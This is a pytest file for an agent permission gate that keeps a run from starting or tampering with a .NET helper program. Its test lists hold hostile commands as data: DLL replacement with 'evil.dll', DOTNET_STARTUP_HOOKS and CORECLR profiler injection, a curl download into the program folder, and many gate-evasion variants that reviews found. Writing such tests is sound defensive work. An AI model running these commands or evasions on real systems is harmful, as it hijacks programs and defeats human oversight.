"""The island in the gate (issue 144). What is typed in it counts as the person's words, so a run may not start it, change its
program, or set what loads code into a .NET program. Reading, listing and naming it stay free, and so does work on its source.
Nothing here is run: the gate only reads the calls."""
import time

import pytest

from cuse import gate as gatemod
from tests.harness.test_gate import file_tool, make, policy, shell, tool  # noqa: F401  (fixtures)


@pytest.fixture
def repo(make, tmp_path, monkeypatch):  # noqa: F811
    """The run works in a cuse repository with a built island, in goal mode with every rule open."""
    gate, ctx = make(mode="goal", rules={"allow": ["shell_run", "delete", "system"]})
    ctx.state["gate_session"] = {(name, k) for k in gatemod.DEFAULT for name in ("shell_run", "write_file")}
    monkeypatch.setattr(gatemod, "SOURCE", gatemod._resolved(ctx.workdir))
    app = ctx.workdir / "island" / "bin" / "app"
    app.mkdir(parents=True)
    for name in ("cuse-island.exe", "cuse-island.dll"):
        (app / name).write_bytes(b"x")
    (ctx.workdir / "island" / "Native.cs").write_text("class Native {}")
    evil = ctx.workdir / "evil" / "bin" / "app"
    evil.mkdir(parents=True)
    (evil / "cuse-island.dll").write_bytes(b"y")
    for staged in ("build/island", "dist/cuse-server/island"):          # what cuse's own build makes
        (ctx.workdir / staged).mkdir(parents=True)
        (ctx.workdir / staged / "cuse-island.exe").write_bytes(b"x")
    return gate, ctx


def refused(d):
    """By this rule, not by another one that happens to refuse the line too."""
    return (d.verdict, d.kind) == ("deny", "hard_deny") and "island" in d.reason


def run(repo, command):
    gate, ctx = repo
    return gate.check(shell(), {"command": command}, ctx)


STARTS = [
    r"island\bin\app\cuse-island.exe", r"& .\island\bin\app\cuse-island.exe --probe x", "./island/bin/app/cuse-island.exe",
    r"cd island\bin\app; .\cuse-island.exe", r"cd island\bin\app; .\cuse-island", "cuse-island", "CUSE-ISLAND.EXE",
    r"Start-Process island\bin\app\cuse-island.exe", "Start-Process cuse-island", "start cuse-island.exe",
    r"dotnet island\bin\app\cuse-island.dll", 'cmd /c "cuse-island.exe"', "bash -c 'cuse-island'", "powershell -Command cuse-island",
    "powershell -NoProfile -Command \"& 'C:/x/island/cuse-island.exe'\"", "echo hi; cuse-island", "echo $(cuse-island.exe)",
    'cuse-is"land".exe', "echo cuse-island.exe | iex", r"& island\bin\app\cuse-*.exe",
    "python -c \"import subprocess; subprocess.run(['island/bin/app/cuse-island.exe'])\"",
    r"$env:CORECLR_ENABLE_PROFILING=1; $env:CORECLR_PROFILER_PATH='evil.dll'; island\bin\app\cuse-island.exe",
]
CHANGES = [
    r"Copy-Item evil.dll island\bin\app\cuse-island.dll", "cp evil.dll island/bin/app/cuse-island.dll", "cp evil.dll ./island/./bin/app/",
    r"cd island\bin\app; Copy-Item ..\..\..\evil.dll cuse-island.dll", "echo x > island/bin/app/cuse-island.dll",
    r"Move-Item evil.dll island\bin\app\cuse-island.dll -Force", r"Remove-Item island\bin\app\cuse-island.dll", r"Remove-Item -Recurse island\bin",
    r"Move-Item island\bin old", r"Rename-Item island\bin\app old", "cp -r evil/bin island/", r"Copy-Item -Recurse evil\* island",
    r"Set-Content island\bin\app\cuse-island.runtimeconfig.json x", r"Copy-Item x.dll ISLAND\BIN\APP\hostfxr.dll",
    "cd island; dotnet publish -c Release -o bin/app",
    "python -c \"open('island/bin/app/hostfxr.dll','wb').write(b'x')\"",
    "python -c \"import shutil; shutil.copy('evil.dll', r'island\\bin\\app\\x.dll')\"",
]
LOADERS = [
    "$env:CORECLR_ENABLE_PROFILING = 1; dotnet x.dll", "$env:CORECLR_PROFILER_PATH='evil.dll'", "set COR_PROFILER={1}", "setx CORECLR_PROFILER {1}",
    "export DOTNET_STARTUP_HOOKS=/x/evil.dll", "DOTNET_STARTUP_HOOKS=evil.dll dotnet x.dll", "env CORECLR_PROFILER_PATH_64=evil.dll dotnet x.dll",
    "[Environment]::SetEnvironmentVariable('DOTNET_STARTUP_HOOKS','evil.dll','User')", "Set-Item env:DOTNET_STARTUP_HOOKS evil.dll",
    r"reg add HKCU\Environment /v DOTNET_STARTUP_HOOKS /d evil.dll", 'cmd /c "set DOTNET_STARTUP_HOOKS=evil.dll && dotnet x.dll"',
    "$env:dotnet_startup_hooks='evil.dll'", "python -c \"import os; os.environ['DOTNET_STARTUP_HOOKS']='evil.dll'\"",
]
FREE = [
    "echo cuse-island", "echo 'start cuse-island.exe'", "rg cuse-island.exe docs", "Get-Process cuse-island", "tasklist | findstr cuse-island.exe",
    'tasklist /fi "imagename eq cuse-island.exe"', r"Get-ChildItem island\bin\app", "ls -la island/bin/app", r"Get-FileHash island\bin\app\cuse-island.dll",
    r"Test-Path island\bin\app\cuse-island.exe", "git diff -- island", "git commit -m 'fix cuse-island.exe start'", "cat island/Native.cs",
    "echo x > island/Native.cs", "cp Native.cs island/", "dotnet build island/cuse-island.csproj", "cd island; dotnet build",
    r"Copy-Item island\bin\app\cuse-island.dll keep.dll", "mkdir islands", "echo x > islands/bin.txt", "echo x > notes/island.md",
    "echo $env:DOTNET_STARTUP_HOOKS", "rg DOTNET_STARTUP_HOOKS cuse", "$env:DOTNET_ROOT='x'; dotnet build", "$env:DOTNET_CLI_TELEMETRY_OPTOUT=1",
    "Remove-Item env:DOTNET_STARTUP_HOOKS", "docker run -e CORECLR_ENABLE_PROFILING=1 app", "python -m pytest tests/harness/test_island.py",
]

# The Opus review, 26 Dec: what got past the first version, and what it refused without need.
REVIEW_STARTS = [
    "Get-Item island/bin/app/cuse-island.exe | Invoke-Item", "Get-Item island/bin/app/cuse-island.exe | Start-Process",
    "Get-ChildItem island/bin/app/*.exe | ForEach-Object { & $_.FullName }", "echo cuse-island.exe | xargs -I% %",
    r"find island/bin/app -name '*.exe' -exec {} \;", "git submodule foreach cuse-island.exe", "git -c alias.x='!cuse-island.exe' x",
    "git bisect run cuse-island.exe", "rg --pre cuse-island.exe x docs",
    r"""python -c "import subprocess; subprocess.run([r'island\bin\app\cuse-island'])" """, r"""python -c "import os; os.startfile(r'island\bin\app\cuse-island')" """,
    'python -c "from cuse import island; island.launch(island.programs()[0])"', "$x = cuse-island", "if (1) { cuse-island }", "Start-Job { cuse-island }",
    "FOO=1 cuse-island", "[Diagnostics.Process]::Start('cuse-island')", "$p = 'island/bin/app/cuse-island.exe'; & $p", "& ('cuse-island')",
    "bash <<'EOF'\ncuse-island.exe\nEOF", 'echo "$(cuse-island.exe)"',
]
REVIEW_CHANGES = [
    "cp -t island/bin/app evil.dll", "cp --target-directory=island/bin/app evil.dll", "Copy-Item -Dest island/bin/app -Path evil.dll",
    'Copy-Item evil.dll "$PWD/island/bin/app/h.dll"', "Copy-Item evil.dll $(pwd)/island/bin/app/", "Copy-Item evil.dll (Join-Path island bin/app)",
    "rm -rf island", "mv island old", r"Remove-Item -Recurse island\b*", "mv island isl; cp evil.dll isl/bin/app/hostfxr.dll; mv isl island",
    "ln -s island j; cp evil.dll j/bin/app/h.dll", "dd if=evil.dll of=island/bin/app/hostfxr.dll", "7z x e.zip -oisland/bin/app",
    "curl -oisland/bin/app/hostfxr.dll https://x.example/a", "dotnet publish evil -o:island/bin/app", "dotnet publish island -p:PublishDir=bin/app/",
    "tar -xf e.tar -C island", "cp evil.dll island/bin/app/h.dll::$DATA", "Get-ChildItem island/bin/app | Remove-Item",
    "$d = 'island/bin/app'; Copy-Item evil.dll $d",
    "python -c \"import zipfile; zipfile.ZipFile('e.zip').extractall('island/bin/app')\"",
    "python -c \"import shutil; shutil.copytree('evil','island',dirs_exist_ok=True)\"",
]
REVIEW_LOADERS = ["setx CORECLR_ENABLE_NOTIFICATION_PROFILERS 1", "$env:DOTNET_ADDITIONAL_DEPS='x'", "echo 'export DOTNET_STARTUP_HOOKS=x' >> profile.sh"]
REVIEW_FREE = [
    "git commit -m \"$(cat <<'EOF'\nfix: the gate guards cuse-island.exe\nEOF\n)\"", "git commit -F - <<'EOF'\ngate: cuse-island.exe is refused\nEOF",
    'git commit -m "guard the island (cuse-island.exe)"', "dotnet publish island -c Release -o build/island", r"Remove-Item -Recurse -Force build\island",
    "rm -rf dist/cuse-server/island", "rm -rf island/bin/Release", "(Get-FileHash island/bin/app/cuse-island.dll).Hash",
    "(Get-Item island/bin/app/cuse-island.exe).VersionInfo", "if (Test-Path island/bin/app/cuse-island.exe) { 'yes' }", "test -f island/bin/app/cuse-island.exe",
    "Get-Process | Where-Object { $_.Path -like '*cuse-island.exe' }", "sha256sum island/bin/app/cuse-island.dll", "du -sh island/bin/app",
    "Resolve-Path island/bin/app", "Get-AuthenticodeSignature island/bin/app/cuse-island.exe", "signtool verify island/bin/app/cuse-island.exe",
    "tar -czf island.tgz island/bin", "Compress-Archive island/bin/app island.zip", "cd island/bin/app; ls; pwd", "Set-Content docs/n.md 'cuse-island.exe'",
    "cat > docs/n.md <<'EOF'\nstart cuse-island.exe by hand\nEOF", "sed -n '/cuse-island.exe/p' docs/a.md",
    "echo $env:DOTNET_STARTUP_HOOKS", "$env:DOTNET_STARTUP_HOOKS", "$env:DOTNET_STARTUP_HOOKS=$null", "env -u DOTNET_STARTUP_HOOKS dotnet build",
    "python -c \"import os; print(os.environ.get('DOTNET_STARTUP_HOOKS'))\"", "$h = (Get-FileHash island/bin/app/cuse-island.dll).Hash; echo $h",
    "Get-ChildItem island/bin/app | Select-Object Name", "python -c \"print(len(open('island/bin/app/cuse-island.dll','rb').read()) > 5)\"",
]

# The second review, the same day.
SECOND_REFUSED = [
    "$d='island/bin/app'; Copy-Item evil.dll $d/hostfxr.dll", "$d='island/bin/app'; Copy-Item evil.dll \"$d/hostfxr.dll\"",
    "[IO.File]::Copy('evil.dll','island/bin/app/hostfxr.dll',$true)", "[IO.File]::WriteAllBytes('island/bin/app/hostfxr.dll', $b)",
    "& (Get-ChildItem island/bin/app/*.exe)", "& (Resolve-Path island/bin/app/cuse-island.exe)", "$e = Get-Item island/bin/app/cuse-island.exe; & $e",
    r"Copy-Item evil.dll -Destination (Resolve-Path island\bin\app)", "$d = Resolve-Path island/bin/app; Copy-Item evil.dll $d",
    "cd island; Copy-Item -Recurse ../evil/bin", "echo 'setx DOTNET_STARTUP_HOOKS x' | cmd", "Copy-Item -De island/bin/app evil.dll",
    "find . -name '*.dll' -delete", "find island -delete", "mv -t old island",
]
SECOND_FREE = [
    "mv docs/a.txt .", r"Move-Item docs\a.txt .", "mv docs island/", "ln -s ../a.txt .", "find . -name '*.pyc' -delete",
    r"find . -name '__pycache__' -exec rm -rf {} \;", "cat docs/designs/island.md | python tool.py", "git diff -- island | python tool.py",
    "rg -l island docs | xargs sed -i s/a/b/", "git grep -l island | xargs wc -l", "cat island.csv | timeout 5 python tool.py",
    "ls 'Treasure Island' | xargs -n1 echo", "Get-ChildItem docs/island* | Remove-Item", "Get-ChildItem island/obj | Remove-Item -Recurse",
    "awk '/cuse-island.exe/' docs/a.md", "python -m pytest tests -k 'cuse-island.exe'", "git -c user.name=x commit -m 'cuse-island.exe is refused'",
    "xxd island/bin/app/cuse-island.dll", "7z a x.zip island/bin/app", "[IO.File]::ReadAllBytes('island/bin/app/cuse-island.dll').Length",
    "$f = 'island/bin/app/cuse-island.dll'; Get-FileHash $f", "$d='island/bin/app'; Copy-Item $d/cuse-island.dll keep.dll", "npm test", "& npm test",
    "rg cuse-island.exe -l | xargs wc -l",
]


@pytest.mark.parametrize("command", STARTS + CHANGES + LOADERS + REVIEW_STARTS + REVIEW_CHANGES + REVIEW_LOADERS + SECOND_REFUSED)
def test_a_line_that_starts_or_changes_the_island_is_refused(repo, command):
    d = run(repo, command)
    assert refused(d), (d.verdict, d.kind, d.reason)


@pytest.mark.parametrize("command", FREE + REVIEW_FREE + SECOND_FREE)
def test_a_line_that_reads_names_or_builds_its_source_is_not(repo, command):
    d = run(repo, command)
    assert "island's" not in d.reason and d.kind != "hard_deny", (d.verdict, d.kind, d.reason)


def test_a_script_the_run_made_is_read_when_it_is_run(repo):
    gate, ctx = repo
    for name, body, command in (("go.ps1", "$x = 1\n& island\\bin\\app\\cuse-island.exe\n", r".\go.ps1"),
                                ("go.py", "import shutil\nshutil.copy('evil.dll', 'island/bin/app/cuse-island.dll')\n", "python go.py")):
        (ctx.workdir / name).write_text(body)
        ctx.state.setdefault("gate_created", set()).add(gatemod._key(ctx.workdir / name))
        assert refused(run(repo, command)), command


@pytest.mark.parametrize("path", ["island/bin/app/cuse-island.dll", "island/bin/app/new.dll", "island/./bin/app/x"])
def test_a_file_tool_may_read_the_program_but_not_change_it(repo, path):
    gate, ctx = repo
    p = ctx.workdir / path
    assert refused(gate.check(file_tool("write_file", "write"), {"path": str(p), "content": "x"}, ctx))
    assert not refused(gate.check(file_tool("read_file", "read"), {"path": str(p)}, ctx))


def test_its_source_can_be_written(repo):
    gate, ctx = repo
    d = gate.check(file_tool("write_file", "write"), {"path": str(ctx.workdir / "island" / "New.cs"), "content": "x"}, ctx)
    assert d.verdict == "allow", d.reason


def test_an_installed_island_is_guarded_wherever_it_is(repo, tmp_path):
    gate, ctx = repo
    installed = tmp_path / "Programs" / "cuse" / "server" / "island"
    installed.mkdir(parents=True)
    (installed / "cuse-island.exe").write_bytes(b"x")
    assert refused(run(repo, f"Copy-Item evil.dll '{installed}\\hostfxr.dll'"))
    assert refused(gate.check(file_tool("write_file", "write"), {"path": str(installed / "x.dll"), "content": "x"}, ctx))


def test_an_app_tool_does_not_start_it(repo):
    gate, ctx = repo
    opens = tool("app_open", "act", facts=lambda args, ctx: {"app": args["app"]})
    assert refused(gate.check(opens, {"app": str(ctx.workdir / "island/bin/app/cuse-island.exe")}, ctx))
    assert not refused(gate.check(opens, {"app": "notepad"}, ctx))


def test_run_code_neither_starts_nor_changes_it(repo):
    assert gatemod._island_code("import subprocess\nsubprocess.run(['cuse-island.exe'])", str(repo[1].workdir))
    assert not gatemod._island_code("print(open('docs/designs/island.md').read())", str(repo[1].workdir))


def test_a_test_the_run_wrote_may_name_the_program(repo):
    gate, ctx = repo
    (ctx.workdir / "test_mine.py").write_text("import subprocess\nNAME = 'cuse-island.exe'\n")
    ctx.state.setdefault("gate_created", set()).add(gatemod._key(ctx.workdir / "test_mine.py"))
    assert not refused(run(repo, "python -m pytest test_mine.py"))
    assert not refused(run(repo, "python test_mine.py"))


def test_the_source_folder_is_not_moved_or_deleted_by_a_file_tool(repo):
    gate, ctx = repo
    d = gate.check(file_tool("delete_file", "write", deletes=True), {"path": str(ctx.workdir / "island")}, ctx)
    assert refused(d), d.reason


@pytest.mark.parametrize("text", ["island " * 3000, "a island/x" * 2000, "island'/" * 5000, "(" * 20000, "echo " + "$(" * 5000, "cp " + "island/a " * 2000,
                                  "cp -r a1 b1 island\n" * 500, "start(" * 8000, "open(a" * 8000])
def test_no_line_makes_the_rule_slow(repo, text):
    began = time.thread_time()
    gatemod._paths_once(lambda: (gatemod._island_shell(text, str(repo[1].workdir), repo[1]), gatemod._island_code(text), gatemod.Call())[-1])()
    assert time.thread_time() - began < 1.5
